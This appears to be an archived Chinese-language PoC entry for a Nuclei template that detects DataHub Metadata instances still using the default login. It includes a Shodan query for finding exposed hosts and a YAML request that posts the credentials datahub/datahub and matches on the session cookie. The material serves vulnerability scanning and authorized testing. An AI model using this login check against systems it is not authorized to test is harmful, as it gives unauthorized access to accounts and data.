---
title: 'datahub-metadata-default-login: DataHub Metadata - Default Login'
cve: ''
severity: 高危
type: ''
vendor: datahub_project
product: DataHub Metadata
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/datahub/datahub-metadata-default-login.yaml
biupoc_url: https://poc.biu.life/ti/rb1-Zlu4CazZxW4oAvbegVFkA1P4xOUkAa20pcQroCiYSkiF3qngKkxxWGgXycQWCMJRqYQO0UiFM1xCoQSqLO0v3CfoPoVqsTg
references:
- https://docs.datahub.com/docs/authentication/changing-default-credentials
- https://github.com/datahub-project/datahub/issues/1620
- https://s4e.io/tools/datahub-metadata-default-login-scanner
- https://docs.datahub.com/docs/authentication
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.2.8
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/datahub/datahub-metadata-default-login.yaml
- https://docs.datahub.com/docs/introduction
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# datahub-metadata-default-login: DataHub Metadata - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rb1-Zlu4CazZxW4oAvbegVFkA1P4xOUkAa20pcQroCiYSkiF3qngKkxxWGgXycQWCMJRqYQO0UiFM1xCoQSqLO0v3CfoPoVqsTg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DataHub Metadata
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DataHub Metadata contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.shodan: http.title:"DataHub"

## PoC

```yaml
id: datahub-metadata-default-login

info:
  name: DataHub Metadata - Default Login
  author: queencitycyber
  severity: high
  description: DataHub Metadata contains a default login vulnerability.  An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://github.com/datahub-project/datahub/blob/master/docs/rfc/active/access-control/access-control.md
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:datahub_project:datahub:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"DataHub"
    product: datahub
    vendor: datahub_project
  tags: datahub,default-login,vuln

http:
  - raw:
      - |
        POST /logIn HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - datahub
      password:
        - datahub

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Set-Cookie: actor=urn:li:corpuser:datahub;'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100930d8de43ad9fdf1a9a7a95bb9d82033cf3d10ddc15bc263c5255b14e84746c002203480e487d96fc4500685788466a9921f52def11afdbd8788ac47602551063537:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_datahub-metadata-default-login-datahub-metadata-default-login.yaml`](../../pocs/2025/2025_datahub-metadata-default-login-datahub-metadata-default-login.yaml)


## 参考链接

- https://docs.datahub.com/docs/authentication/changing-default-credentials
- https://github.com/datahub-project/datahub/issues/1620
- https://s4e.io/tools/datahub-metadata-default-login-scanner
- https://docs.datahub.com/docs/authentication
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.2.8
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/datahub/datahub-metadata-default-login.yaml
- https://docs.datahub.com/docs/introduction
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
